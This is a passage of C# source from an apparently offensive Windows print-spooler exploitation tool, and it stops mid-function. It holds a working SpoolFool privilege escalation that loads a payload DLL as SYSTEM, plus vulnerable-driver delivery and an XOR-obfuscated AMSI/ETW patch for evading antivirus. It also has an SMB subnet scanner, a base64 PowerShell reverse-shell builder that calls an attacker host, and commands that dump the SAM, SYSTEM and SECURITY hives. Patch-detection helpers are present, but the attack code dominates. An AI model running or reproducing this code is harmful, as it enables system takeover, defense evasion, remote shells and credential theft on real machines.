                Say($"  [*] creating printer '{printerName}' (driver: {driverName}) ...");
                var pi = new PRINTER_INFO_2();
                pi.pPrinterName = printerName;
                pi.pDriverName = driverName;
                pi.pPortName = "PORTPROMPT:";
                pi.pPrintProcessor = "winprint";
                pi.pDatatype = "RAW";
                hPrinter = AddPrinter("", 2, ref pi);
                if (hPrinter == IntPtr.Zero)
                {
                    Say("  [-] could not open or create printer (needs 'Manage Printers' on servers).");
                    return XResult.Blocked;
                }
                createdPrinter = true;
                Say("  [+] created printer");
            }

            // ---- create the writable subdir inside the driver directory ----
            if (!Directory.Exists(targetDir))
            {
                Directory.CreateDirectory(baseDir);
                int r = SetPrinterDataSz(hPrinter, "\\", "SpoolDirectory", linkDir);
                if (r != 0)
                {
                    Say($"  [-] SetPrinterDataEx(SpoolDirectory) failed (0x{r:X8}).");
                    CleanupSpoolFool(hPrinter, createdPrinter, baseDir, targetDir, targetDll);
                    return XResult.Blocked;
                }
                Say($"  [+] spool directory set: {linkDir}");

                // junction: baseDir -> driverDir (convert the existing dir in-place)
                if (!MakeJunction(baseDir, driverDir))
                {
                    Say("  [-] failed to create junction.");
                    CleanupSpoolFool(hPrinter, createdPrinter, baseDir, targetDir, targetDll);
                    return XResult.Blocked;
                }
                Say($"  [+] junction: {baseDir} -> {driverDir}");

                // restart the spooler (AppVTerminator -> TerminateProcess -> SCM restart)
                string terminator = @"C:\Windows\System32\AppVTerminator.dll";
                SetPrinterDataSz(hPrinter, "CopyFiles\\", "Module", terminator);
                Say("  [*] forcing spooler restart (AppVTerminator) ...");

                // The reference PoC re-opens the printer in a loop after the crash: that
                // OpenPrinter call is the trigger that makes the spooler run
                // BuildPrinterInfo, which creates the spool directory (through the UNC
                // path + junction). The service status flips to Running *before* the
                // printer is (lazily) initialized, so passively polling for the dir is
                // not enough -- we must actively open the printer to drive it.
                IntPtr reopened = IntPtr.Zero;
                var reopenDefaults = new PRINTER_DEFAULTS { pDatatype = null, pDevMode = IntPtr.Zero, DesiredAccess = PRINTER_ALL_ACCESS };
                bool restarted = false;
                int waited = 0;
                while (waited < 90000)
                {
                    System.Threading.Thread.Sleep(2000);
                    waited += 2000;
                    if (OpenPrinter(printerName, out reopened, ref reopenDefaults) && reopened != IntPtr.Zero)
                    {
                        hPrinter = reopened;
                        restarted = true;
                        break;
                    }
                }
                if (!restarted)
                {
                    Say("  [-] spooler did not come back up.");
                    CleanupSpoolFool(hPrinter, createdPrinter, baseDir, targetDir, targetDll);
                    return XResult.Blocked;
                }
                Say("  [+] spooler restarted");

                // BuildPrinterInfo runs synchronously inside the OpenPrinter that
                // succeeded above; give it a beat, then confirm the subdir exists.
                if (!WaitForDir(targetDir, 15000))
                {
                    Say("  [-] writable subdir was not created (patch likely present).");
                    CleanupSpoolFool(hPrinter, createdPrinter, baseDir, targetDir, targetDll);
                    return XResult.Blocked;
                }
                Say($"  [+] writable subdir created: {targetDir}");
            }

            // ---- copy payload DLL into the writable subdir and load it as SYSTEM ----
            File.Copy(PayloadPath, targetDll, true);
            if (!File.Exists(targetDll))
            {
                Say("  [-] failed to copy payload DLL into the writable subdir.");
                CleanupSpoolFool(hPrinter, createdPrinter, baseDir, targetDir, targetDll);
                return XResult.Error;
            }

            // Grant SYSTEM read+execute on the DLL: it was copied by this (admin)
            // process, and the spooler (SYSTEM) must be able to load it. Matches the
            // reference PoC, which does the same before setting CopyFiles\Module.
            try
            {
                var fs = File.GetAccessControl(targetDll);
                fs.AddAccessRule(new System.Security.AccessControl.FileSystemAccessRule(
                    @"NT AUTHORITY\SYSTEM",
                    System.Security.AccessControl.FileSystemRights.ReadAndExecute,
                    System.Security.AccessControl.AccessControlType.Allow));
                File.SetAccessControl(targetDll, fs);
            }
            catch (Exception aclEx) { Say($"  [!] ACL grant on payload DLL failed: {aclEx.Message}"); }

            Say($"  [*] loading payload DLL as SYSTEM: {targetDll}");
            int loadRc = SetPrinterDataSz(hPrinter, "CopyFiles\\", "Module", targetDll);
            if (loadRc != 0)
                Say($"  [-] SetPrinterDataEx(CopyFiles\\Module) failed (0x{loadRc:X8}).");

            bool ran;
            if (detached)
            {
                ran = WaitForSpawn(15000);
                Say(ran ? "  [+] process spawned as SYSTEM (detached)." : "  [+] DLL loaded, but no spawn marker appeared.");
            }
            else
            {
                WaitForDone(15000);
                if (File.Exists(OUT_PATH))
                {
                    Say("  [+] command output (SYSTEM):");
                    Say(ReadOutput().Trim());
                    ran = true;
                }
                else
                {
                    Say("  [+] DLL loaded, but no output file appeared.");
                    ran = false;
                }
            }

            CleanupSpoolFool(hPrinter, createdPrinter, baseDir, targetDir, targetDll);
            return ran ? XResult.Success : XResult.Error;
        }
        catch (Exception e)
        {
            Say($"[!] SpoolFool failed: {e.Message}");
            CleanupSpoolFool(hPrinter, createdPrinter, baseDir, targetDir, Path.Combine(targetDir, Path.GetFileName(PayloadPath)));
            return XResult.Error;
        }
    }

    static void CleanupSpoolFool(IntPtr hPrinter, bool createdPrinter, string baseDir, string targetDir, string targetDll)
    {
        try { if (hPrinter != IntPtr.Zero) { if (createdPrinter) DeletePrinter(hPrinter); else ClosePrinter(hPrinter); } } catch { }
        try { File.Delete(targetDll); } catch { }
        try { Directory.Delete(targetDir); } catch { }
        try { MakeRmdir(baseDir); } catch { }
        Cleanup();
    }

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern IntPtr CreateFile(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool DeviceIoControl(IntPtr hDevice, uint dwIoControlCode, IntPtr InBuffer, int nInBufferSize, IntPtr OutBuffer, int nOutBufferSize, out int pBytesReturned, IntPtr lpOverlapped);

    const uint GENERIC_WRITE = 0x40000000;
    const uint FILE_SHARE_READ = 0x1, FILE_SHARE_WRITE = 0x2, FILE_SHARE_DELETE = 0x4;
    const uint OPEN_EXISTING = 3;
    const uint FILE_FLAG_OPEN_REPARSE_POINT = 0x00200000;
    const uint FILE_FLAG_BACKUP_SEMANTICS = 0x02000000;
    const uint FSCTL_SET_REPARSE_POINT = 0x000900A4;
    const uint IO_REPARSE_TAG_MOUNT_POINT = 0xA0000003;

    [StructLayout(LayoutKind.Sequential)]
    struct REPARSE_DATA_BUFFER
    {
        public uint ReparseTag;
        public ushort ReparseDataLength;
        public ushort Reserved;
        public ushort SubstituteNameOffset;
        public ushort SubstituteNameLength;
        public ushort PrintNameOffset;
        public ushort PrintNameLength;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 0x3ff0)] public byte[] PathBuffer;
    }

    // Create a directory junction (mount point) using the reparse-point API, exactly
    // as the ly4k SpoolFool PoC does (converts the existing dir in-place).
    static bool MakeJunction(string link, string target)
    {
        try
        {
            if (!Directory.Exists(target)) return false;
            if (!Directory.Exists(link)) Directory.CreateDirectory(link);

            IntPtr h = CreateFile(link, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS, IntPtr.Zero);
            if (h == new IntPtr(-1)) return false;

            byte[] targetBytes = System.Text.Encoding.Unicode.GetBytes(@"\??\" + Path.GetFullPath(target));
            var rd = new REPARSE_DATA_BUFFER();
            rd.ReparseTag = IO_REPARSE_TAG_MOUNT_POINT;
            rd.ReparseDataLength = (ushort)(targetBytes.Length + 12);
            rd.Reserved = 0;
            rd.SubstituteNameOffset = 0;
            rd.SubstituteNameLength = (ushort)targetBytes.Length;
            rd.PrintNameOffset = (ushort)(targetBytes.Length + 2);
            rd.PrintNameLength = 0;
            rd.PathBuffer = new byte[0x3ff0];
            Array.Copy(targetBytes, rd.PathBuffer, targetBytes.Length);

            int bufSize = Marshal.SizeOf(rd);
            IntPtr inBuf = Marshal.AllocHGlobal(bufSize);
            bool ok;
            try
            {
                Marshal.StructureToPtr(rd, inBuf, false);
                int bytesReturned;
                ok = DeviceIoControl(h, FSCTL_SET_REPARSE_POINT, inBuf, targetBytes.Length + 20,
                    IntPtr.Zero, 0, out bytesReturned, IntPtr.Zero);
            }
            finally { Marshal.FreeHGlobal(inBuf); }
            CloseHandle(h);
            return ok;
        }
        catch { return false; }
    }

    static bool MakeRmdir(string path)
    {
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c rmdir \"" + path + "\"");
            psi.CreateNoWindow = true;
            psi.UseShellExecute = false;
            var p = System.Diagnostics.Process.Start(psi);
            p.WaitForExit(10000);
            return true;
        }
        catch { return false; }
    }

    static bool WaitForSpoolerRestart(int timeoutMs)
    {
        int waited = 0;
        // first wait for it to die
        while (IsSpoolerRunning() && waited < 15000) { System.Threading.Thread.Sleep(500); waited += 500; }
        // then wait for it to come back
        while (!IsSpoolerRunning() && waited < timeoutMs) { System.Threading.Thread.Sleep(1000); waited += 1000; }
        if (!IsSpoolerRunning()) return false;
        // give it a moment to finish initializing (create the spool dir)
        System.Threading.Thread.Sleep(3000);
        return true;
    }

    static bool WaitForDir(string path, int timeoutMs)
    {
        int waited = 0;
        while (!Directory.Exists(path) && waited < timeoutMs)
        {
            System.Threading.Thread.Sleep(1000);
            waited += 1000;
        }
        return Directory.Exists(path);
    }

    // ---- BYOVD remote delivery (itm4n "Package Point and Print", target-side step) ----
    // Connects to a malicious print server's shared printer so the spooler downloads
    // and installs its vulnerable driver. Chain with `--exploit gdl` afterwards.
    static bool ByovdDelivery(string serverShare, string creds)
    {
        try
        {
            // strip leading backslashes and split host from share
            string target = serverShare.TrimStart(new char[] { '\\' });
            int slash = target.IndexOf('\\');
            string host = slash > 0 ? target.Substring(0, slash) : target;

            if (!string.IsNullOrEmpty(creds))
            {
                var p = creds.Split(new char[] { ':' }, 2);
                string u = p[0], pw = p.Length > 1 ? p[1] : "";
                var psi = new System.Diagnostics.ProcessStartInfo("cmd.exe",
                    "/c cmdkey /add:" + host + " /user:" + u + " /pass:" + pw);
                psi.CreateNoWindow = true;
                psi.UseShellExecute = false;
                var cp = System.Diagnostics.Process.Start(psi);
                cp.WaitForExit(10000);
                Say($"  [*] stored credentials for {host} (cmdkey)");
            }

            Say($"  [*] adding remote printer: {serverShare}");
            bool ok = AddPrinterConnection(serverShare);
            int err = Marshal.GetLastWin32Error();
            if (ok)
                Say($"  [+] remote printer installed: {serverShare} (driver pulled)");
            else
                Say($"  [-] AddPrinterConnection failed, GetLastError=0x{err:X8}");

            if (!string.IsNullOrEmpty(creds))
            {
                try
                {
                    var psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c cmdkey /delete:" + host);
                    psi.CreateNoWindow = true; psi.UseShellExecute = false;
                    System.Diagnostics.Process.Start(psi).WaitForExit(5000);
                }
                catch { }
            }
            return ok;
        }
        catch (Exception e)
        {
            Say($"[!] BYOVD delivery failed: {e.Message}");
            return false;
        }
    }

    // ---- Embedded BYOVD driver install (airgapped: no print server / no internet) ----
    // Installs the embedded Lexmark Universal v2 (ACIDDAMAGE / CVE-2021-35449) driver
    // locally: expand CAB -> pnputil /add-driver -> Add-PrinterDriver. Requires admin
    // (pnputil writes to the driver store). Chain with `--exploit gdl`.
    static bool InstallEmbeddedDriver(string which)
    {
        if (!which.Equals("acid", StringComparison.OrdinalIgnoreCase) &&
            !which.Equals("lexmark", StringComparison.OrdinalIgnoreCase))
        {
            Say($"[!] unknown embedded driver '{which}' (known: acid / lexmark)");
            return false;
        }
        try
        {
            string dir = @"C:\Users\Public\spk" + Sfx;
            Directory.CreateDirectory(dir);
            string cabPath = Path.Combine(dir, "LMUD1o40.cab");
            Say("  [*] writing embedded Lexmark driver CAB ...");
            File.WriteAllBytes(cabPath, Drivers.LexmarkCab);

            Say("  [*] expanding CAB ...");
            RunCmd("expand.exe \"" + cabPath + "\" -F:* \"" + dir + "\"");

            Say("  [*] pnputil /add-driver (requires admin) ...");
            int rc = RunCmd("pnputil /add-driver \"" + Path.Combine(dir, "LMUD1o40.inf") + "\" /install");
            Say($"      pnputil exit code = {rc}");

            Say("  [*] Add-PrinterDriver ...");
            RunCmd("powershell -nop -enc " + PsEnc("Add-PrinterDriver -Name 'Lexmark Universal v2' -ErrorAction SilentlyContinue"));

            // verify
            bool installed = GetPrinterDrivers().Exists(d => d.IndexOf("Lexmark", StringComparison.OrdinalIgnoreCase) >= 0);
            Say(installed
                ? "  [+] embedded Lexmark driver installed"
                : "  [-] driver did not appear in the driver list (pnputil may have failed).");

            // seed a printer so the spooler generates the world-writable GDL
            // (C:\ProgramData\Lexmark Universal v2\Universal Color Laser.gdl)
            if (installed)
            {
                Say("  [*] seeding printer to generate the GDL ...");
                var pi = new PRINTER_INFO_2();
                pi.pDriverName = "Lexmark Universal v2";
                pi.pPrinterName = "seed" + DriverTag;
                pi.pPortName = "LPT1:";
                pi.pPrintProcessor = "WinPrint";
                pi.pDatatype = "RAW";
                pi.Attributes = 0x00001000 + 0x00000020;
                IntPtr h = AddPrinter(null, 2, ref pi);
                if (h != IntPtr.Zero) { System.Threading.Thread.Sleep(1500); DeletePrinter(h); }
                string gdl = Path.Combine(GDL_DIR, GDL_FILE);
                Say(File.Exists(gdl)
                    ? "  [+] GDL generated (now run --exploit gdl)"
                    : "  [-] GDL not generated (was the driver installed?); still try --exploit gdl.");
            }

            // clean up the extracted CAB dir (the installed driver + ProgramData GDL remain)
            try { Directory.Delete(dir, true); } catch { }
            return installed;
        }
        catch (Exception e)
        {
            Say($"[!] install-driver failed: {e.Message}");
            return false;
        }
    }

    static int RunCmd(string cmdline)
    {
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + cmdline);
            psi.CreateNoWindow = true;
            psi.UseShellExecute = false;
            var p = System.Diagnostics.Process.Start(psi);
            p.WaitForExit(60000);
            return p.ExitCode;
        }
        catch { return -1; }
    }

    // =====================================================================
    // Evasion (AMSI/ETW patch, in-process — lab-grade; see notes)
    // =====================================================================

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
    static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32.dll")]
    static extern IntPtr GetProcAddress(IntPtr hModule, string proc);
    [DllImport("kernel32.dll")]
    static extern bool VirtualProtect(IntPtr addr, uint size, uint newProt, out uint oldProt);

    static void ApplyEvasion()
    {
        Say("  [*] applying AMSI/ETW patch (in-process, lab-grade) ...");
        // Patch bytes are XOR-obfuscated so the literal AMSI bypass prologue is not
        // statically signatured (Defender flags it as VirTool:Win64/HBPAmsibyp).
        PatchBytes(GetProcAddress(LoadLibrary("amsi.dll"), "AmsiScanBuffer"),
            D(new byte[] { 0xED, 0x02, 0x55, 0x52, 0xD5, 0x96 }, 0x55),  // mov eax,0x80070057 ; ret
            "AMSI (AmsiScanBuffer)");
        PatchBytes(GetProcAddress(LoadLibrary("ntdll.dll"), "EtwEventWrite"),
            D(new byte[] { 0x66, 0x95, 0x96 }, 0x55),  // xor eax,eax ; ret
            "ETW (EtwEventWrite)");
    }

    // XOR-decode a byte array (obfuscation for embedded patch bytes / payload).
    static byte[] D(byte[] e, byte k) { var r = new byte[e.Length]; for (int i = 0; i < e.Length; i++) r[i] = (byte)(e[i] ^ k); return r; }

    static void PatchBytes(IntPtr addr, byte[] patch, string what)
    {
        if (addr == IntPtr.Zero) { Say($"  [-] {what}: symbol not found."); return; }
        try
        {
            uint old;
            VirtualProtect(addr, (uint)patch.Length, 0x40, out old);
            Marshal.Copy(patch, 0, addr, patch.Length);
            VirtualProtect(addr, (uint)patch.Length, old, out old);
            Say($"  [+] {what}: patched.");
        }
        catch (Exception e) { Say($"  [-] {what}: patch failed ({e.Message})."); }
    }

    // =====================================================================
    // Remote detection (CIDR scan — SMB/445 reachability probe)
    // =====================================================================

    static int RemoteScan(string cidr)
    {
        var ips = ExpandCidr(cidr);
        if (ips.Count == 0) { Say("[!] could not parse CIDR '" + cidr + "'."); return 2; }
        Say($"=== Remote SMB/445 probe ({cidr}, {ips.Count} hosts) ===");

        var results = new System.Collections.Concurrent.ConcurrentDictionary<string, string>();
        var threads = new List<System.Threading.Thread>();
        foreach (var ip in ips)
        {
            string ipc = ip;
            var t = new System.Threading.Thread(() => { results[ipc] = ProbeSmb(ipc); });
            t.IsBackground = true;
            t.Start();
            threads.Add(t);
        }
        foreach (var t in threads) t.Join(8000);

        int reachable = 0;
        foreach (var ip in ips)
        {
            string r;
            results.TryGetValue(ip, out r);
            r = r ?? "timeout";
            SayML("SCAN\t" + ip + "\t" + r);
            Say("  " + ip + " -> " + r);
            if (r == "445-open") reachable++;
        }
        Say("  note: '445-open' = SMB reachable. Full MS-RPRN patch-status fingerprinting (RpcAddPrinterDriverEx over spoolss) is a follow-up.");
        return reachable > 0 ? 0 : 1;
    }

    static string ProbeSmb(string ip)
    {
        try
        {
            using (var c = new System.Net.Sockets.TcpClient())
            {
                var task = c.ConnectAsync(ip, 445);
                if (task.Wait(2000) && c.Connected)
                    return "445-open";
                return "445-closed";
            }
        }
        catch { return "445-closed"; }
    }

    static List<string> ExpandCidr(string cidr)
    {
        var res = new List<string>();
        try
        {
            var parts = cidr.Split(new char[] { '/' });
            var ipb = System.Net.IPAddress.Parse(parts[0]).GetAddressBytes();
            if (ipb.Length != 4) return res;
            int prefix = parts.Length > 1 ? int.Parse(parts[1]) : 32;
            uint baseIp = ((uint)ipb[0] << 24) | ((uint)ipb[1] << 16) | ((uint)ipb[2] << 8) | ipb[3];
            uint hostBits = (uint)(32 - prefix);
            long count = 1L << (int)hostBits;
            if (count > 65536) count = 65536;   // safety cap
            for (long i = 0; i < count; i++)
            {
                uint ip = baseIp + (uint)i;
                res.Add(((ip >> 24) & 0xFF) + "." + ((ip >> 16) & 0xFF) + "." + ((ip >> 8) & 0xFF) + "." + (ip & 0xFF));
            }
        }
        catch { }
        return res;
    }

    // =====================================================================
    // Detection helpers
    // =====================================================================

    static readonly string PNP_PATH = @"SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint";
    static readonly string PKG_PNP_PATH = @"SOFTWARE\Policies\Microsoft\Windows NT\Printers\PackagePointAndPrint";
    // Approved "Package Point and Print" servers (ListofServers subkey: "1","2",... REG_SZ).
    static List<string> GetApprovedServers()
    {
        var servers = new List<string>();
        try
        {
            using (var key = Registry.LocalMachine.OpenSubKey(PKG_PNP_PATH + @"\ListofServers"))
            {
                if (key != null)
                    foreach (var n in key.GetValueNames())
                    {
                        var v = key.GetValue(n);
                        if (v != null && !string.IsNullOrEmpty(v.ToString()))
                            servers.Add(v.ToString());
                    }
            }
        }
        catch { }
        return servers;
    }

    class Row { public string Id, Primitive, Cve, Verdict, Evidence;
        public Row(string i, string p, string c, string v, string e) { Id=i; Primitive=p; Cve=c; Verdict=v; Evidence=e; } }

    // SKU-aware patch check. Returns true when the build is patched for the CVE.
    // (A single linear comparison across SKUs is wrong: on Windows 10 21H2 the
    // major build 19044 is always < 20348 even when fully patched.)
    static bool IsPatched(int maj, int ubr, string which)
    {
        switch (which)
        {
            case "A1":   // CVE-2021-1675 — the June 2021 fix was incomplete, so
                         // the effective threshold is the July 2021 OOB (A2)
            case "A2":   // CVE-2021-34527 — July 2021 out-of-band
                if (maj >= 22000) return true;               // Windows 11
                if (maj >= 20348) return true;               // Server 2022 shipped post-July-2021
                if (maj >= 19041) return ubr >= 1151;        // 2004/20H2/21H1/21H2 (KB5004945)
                if (maj >= 18363) return ubr >= 1679;        // 1909 (KB5004946)
                if (maj >= 17763) return ubr >= 2028;        // 1809 / Server 2019 (KB5004947)
                if (maj >= 14393) return ubr >= 4532;        // Server 2016 (KB5004948)
                return true;                                  // older/unknown: assume patched
            case "A4":   // CVE-2022-21999 — February 2022
                if (maj >= 22621) return true;               // Windows 11 22H2+
                if (maj >= 22000) return ubr >= 493;         // Windows 11 21H2 (KB5010386)
                if (maj >= 20348) return ubr >= 500;         // Server 2022
                if (maj >= 19041) return ubr >= 1526;        // 2004/20H2/21H1/21H2 (KB5010342)
                if (maj >= 17763) return ubr >= 2458;        // 1809 / Server 2019
                if (maj >= 14393) return ubr >= 4886;        // Server 2016 (KB5010359)
                return true;
        }
        return true;
    }

    static Row ClassifyPatchSku(string id, string prim, string cve, string build, string which, bool spooler)
    {
        int maj, ubr;
        if (!TryParseBuild(build, out maj, out ubr))
            return new Row(id, prim, cve, "unknown", "could not parse build " + build);
        bool patched = IsPatched(maj, ubr, which);
        if (!patched)
            return new Row(id, prim, cve, spooler ? "VULNERABLE (patch missing)" : "VULNERABLE-not-exploitable (spooler stopped)",
                $"build {build} below the {cve} patch threshold");
        return new Row(id, prim, cve, "not-vulnerable", $"build {build} >= {cve} patch threshold");
    }

    static Row Override(Row r, string verdict, string evidence) { r.Verdict = verdict; r.Evidence = evidence; return r; }

    // Map a (vulnerable, spooler-running) pair to the 4-tier verdict.
    static string Tier(bool vulnerable, bool spoolerRunning, string note)
    {
        if (!vulnerable) return "not-vulnerable";
        if (!spoolerRunning) return "vulnerable-not-exploitable (spooler stopped)";
        return "EXPLOITABLE" + (note.Length > 0 ? " (" + note + ")" : "");
    }

    static void PrintTable(List<Row> rows)
    {
        Say("=== Classification ===");
        Say($"{"ID",-3} {"Primitive",-28} {"CVE",-16} {"Verdict",-36} Evidence");
        foreach (var r in rows)
            Say($"{r.Id,-3} {r.Primitive,-28} {r.Cve,-16} {r.Verdict,-36} {r.Evidence}");
        Say("");
        Say("Tiers: not-vulnerable / vulnerable-not-exploitable / exploitable / confirmed");
    }

    static string GetBuild()
    {
        int major = 0, ubr = 0;
        object b = Registry.GetValue(@"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion", "CurrentBuildNumber", null);
        object u = Registry.GetValue(@"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion", "UBR", null);
        if (b != null) int.TryParse(b.ToString(), out major);
        if (u != null) int.TryParse(u.ToString(), out ubr);
        return major + "." + ubr;
    }

    static bool TryParseBuild(string build, out int major, out int ubr)
    {
        major = 0; ubr = 0;
        var parts = build.Split(new char[] { '.' });
        return parts.Length >= 1 && int.TryParse(parts[0], out major) &&
               (parts.Length < 2 || int.TryParse(parts[1], out ubr));
    }

    static bool IsSpoolerRunning()
    {
        try { using (var sc = new ServiceController("Spooler")) return sc.Status == ServiceControllerStatus.Running; }
        catch { return false; }
    }

    static int? GetDword(string path, string name)
    {
        object v = Registry.GetValue(@"HKEY_LOCAL_MACHINE\" + path, name, null);
        if (v == null) return null;
        int i; return int.TryParse(v.ToString(), out i) ? i : (int?)null;
    }

    // Known-vulnerable signed printer drivers used in BYOVD / Concealed Position chains
    // (jacob-baines/concealed_position). Each maps to a driver name as it appears in
    // Get-PrinterDriver / the spooler registry.
    static readonly string[] VULN_DRIVERS = {
        "Lexmark Universal v2",           // ACIDDAMAGE   / CVE-2021-35449 (GDL traversal)
        "Canon TR150 series",             // RADIANTDAMAGE / CVE-2021-38085 (DLL race)
        "PCL6 Driver for Universal Print",// POISONDAMAGE  / CVE-2019-19363 (Ricoh, DLL race)
    };

    static List<string> GetPrinterDrivers()
    {
        var names = new List<string>();
        try
        {
            foreach (var ver in new[] { "Version-3", "Version-4" })
            {
                using (var key = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Control\Print\Environments\Windows x64\Drivers\" + ver))
                {
                    if (key != null)
                        foreach (var n in key.GetSubKeyNames())
                            names.Add(n);
                }
            }
        }
        catch { }
        return names;
    }

    // Return the installed drivers that match a known-vulnerable BYOVD driver.
    static List<string> GetVulnerableDrivers(List<string> drivers)
    {
        var found = new List<string>();
        foreach (var d in drivers)
            foreach (var v in VULN_DRIVERS)
                if (d.IndexOf(v, StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    found.Add(v);
                    break;
                }
        return found;
    }

    // Pick an installed printer driver for the SpoolFool trigger printer (any driver
    // works — we only need a printer handle to set SpoolDirectory). Prefer the XPS
    // Document Writer; fall back to the first installed driver.
    static string GetSpoolFoolDriver()
    {
        var drivers = GetPrinterDrivers();
        foreach (var d in drivers)
            if (d.IndexOf("XPS Document Writer", StringComparison.OrdinalIgnoreCase) >= 0)
                return d;
        foreach (var d in drivers)
            if (d.IndexOf("Print To PDF", StringComparison.OrdinalIgnoreCase) >= 0)
                return d;
        return drivers.Count > 0 ? drivers[0] : "Microsoft Print To PDF";
    }

    // The path of an already-installed printer driver's main DLL (needed as a
    // valid pDriverPath when adding a new driver). Reads the spooler registry.
    static string GetExistingDriverPath()
    {
        string dir = @"C:\Windows\System32\spool\drivers\x64\3\";
        try
        {
            using (var key = Registry.LocalMachine.OpenSubKey(
                @"SYSTEM\CurrentControlSet\Control\Print\Environments\Windows x64\Drivers\Version-3"))
            {
                if (key == null) return null;
                foreach (var name in key.GetSubKeyNames())
                {
                    using (var dk = key.OpenSubKey(name))
                    {
                        var driver = dk.GetValue("Driver") as string;
                        if (!string.IsNullOrEmpty(driver))
                        {
                            string full = dir + driver;
                            if (File.Exists(full)) return full;
                            // maybe a versioned subdir
                            foreach (var sub in Directory.GetDirectories(dir))
                            {
                                string alt = Path.Combine(sub, driver);
                                if (File.Exists(alt)) return alt;
                            }
                        }
                    }
                }
            }
        }
        catch { }
        return null;
    }

    static string Fmt(int? v) => v.HasValue ? v.Value.ToString() : "(absent)";

    // =====================================================================
    // Context / privilege awareness
    // =====================================================================

    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool OpenProcessToken(IntPtr h, uint access, out IntPtr tok);
    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool GetTokenInformation(IntPtr tok, int cls, IntPtr info, uint len, out uint ret);
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern bool LookupPrivilegeName(string sys, ref long luid, System.Text.StringBuilder name, ref uint len);
    [DllImport("kernel32.dll")]
    static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr h);

    const int TokenPrivileges = 3;
    const uint TOKEN_QUERY = 0x0008;
    const uint SE_PRIVILEGE_ENABLED = 0x00000002;

    static Dictionary<string, bool> GetPrivileges()
    {
        var res = new Dictionary<string, bool>();
        IntPtr tok;
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, out tok)) return res;
        try
        {
            uint need;
            GetTokenInformation(tok, TokenPrivileges, IntPtr.Zero, 0, out need);
            if (need == 0) return res;
            IntPtr buf = Marshal.AllocHGlobal((int)need);
            try
            {
                if (!GetTokenInformation(tok, TokenPrivileges, buf, need, out need)) return res;
                uint count = (uint)Marshal.ReadInt32(buf);
                IntPtr p = IntPtr.Add(buf, 4);
                for (uint i = 0; i < count; i++)
                {
                    long luid = Marshal.ReadInt64(p);
                    uint attrs = (uint)Marshal.ReadInt32(IntPtr.Add(p, 8));
                    var sb = new System.Text.StringBuilder(128);
                    uint nl = (uint)sb.Capacity;
                    if (LookupPrivilegeName(null, ref luid, sb, ref nl))
                        res[sb.ToString()] = (attrs & SE_PRIVILEGE_ENABLED) != 0;
                    p = IntPtr.Add(p, 12);
                }
            }
            finally { Marshal.FreeHGlobal(buf); }
        }
        catch { }
        finally { CloseHandle(tok); }
        return res;
    }

    static bool IsAdmin()
    {
        try
        {
            var id = System.Security.Principal.WindowsIdentity.GetCurrent();
            var p = new System.Security.Principal.WindowsPrincipal(id);
            return p.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
        }
        catch { return false; }
    }

    static string Whoami()
    {
        try { return System.Security.Principal.WindowsIdentity.GetCurrent().Name; }
        catch { return "?"; }
    }

    static bool IsSystem()
    {
        return Whoami().IndexOf("system", StringComparison.OrdinalIgnoreCase) >= 0 &&
               Whoami().IndexOf("nt authority", StringComparison.OrdinalIgnoreCase) >= 0;
    }

    // Report the current token and return true if we are already SYSTEM (no LPE needed).
    static bool ReportContext()
    {
        Say("=== Context ===");
        Say($"  User        : {Whoami()}");
        Say($"  Administrator: {(IsAdmin() ? "yes" : "no")}");
        var privs = GetPrivileges();
        foreach (var name in new[] { "SeImpersonatePrivilege", "SeDebugPrivilege", "SeLoadDriverPrivilege", "SeTcbPrivilege", "SeAssignPrimaryTokenPrivilege" })
            if (privs.ContainsKey(name))
                Say($"  {name,-28}: {(privs[name] ? "Enabled" : "Disabled")}");
        if (IsAdmin() && !IsSystem())
            Say("  note: running as admin — Point&Print restrictions (A2/B1) do not bind this context; driver install is permitted regardless.");
        Say("");
        return IsSystem();
    }

    // =====================================================================
    // Command builders (Tier 2 convenience wrappers around --command)
    // =====================================================================

    static string PsEnc(string script)
    {
        return Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(script));
    }

    static string ReverseShellCommand(string host, int port)
    {
        string ps = "$c=New-Object Net.Sockets.TCPClient('" + host + "'," + port + ");" +
                    "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};" +
                    "while(($i=$s.Read($b,0,$b.Length)) -ne 0){" +
                    "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);" +
                    "$r=(iex $d 2>&1|Out-String);$x=$r+'PS '+(pwd).Path+'> ';" +
                    "$y=([text.encoding]::ASCII).GetBytes($x);$s.Write($y,0,$y.Length)}";
        return "powershell -nop -enc " + PsEnc(ps);
    }

    static string DumpCredsCommand()
    {
        // reg save SAM/SYSTEM/SECURITY for offline parsing (no lsass touching).
        return "reg save HKLM\\SAM C:\\Users\\Public\\~sam.save /y & " +
               "reg save HKLM\\SYSTEM C:\\Users\\Public\\~sys.save /y & " +
               "reg save HKLM\\SECURITY C:\\Users\\Public\\~sec.save /y";
    }

    static string DumpLsassCommand()
    {
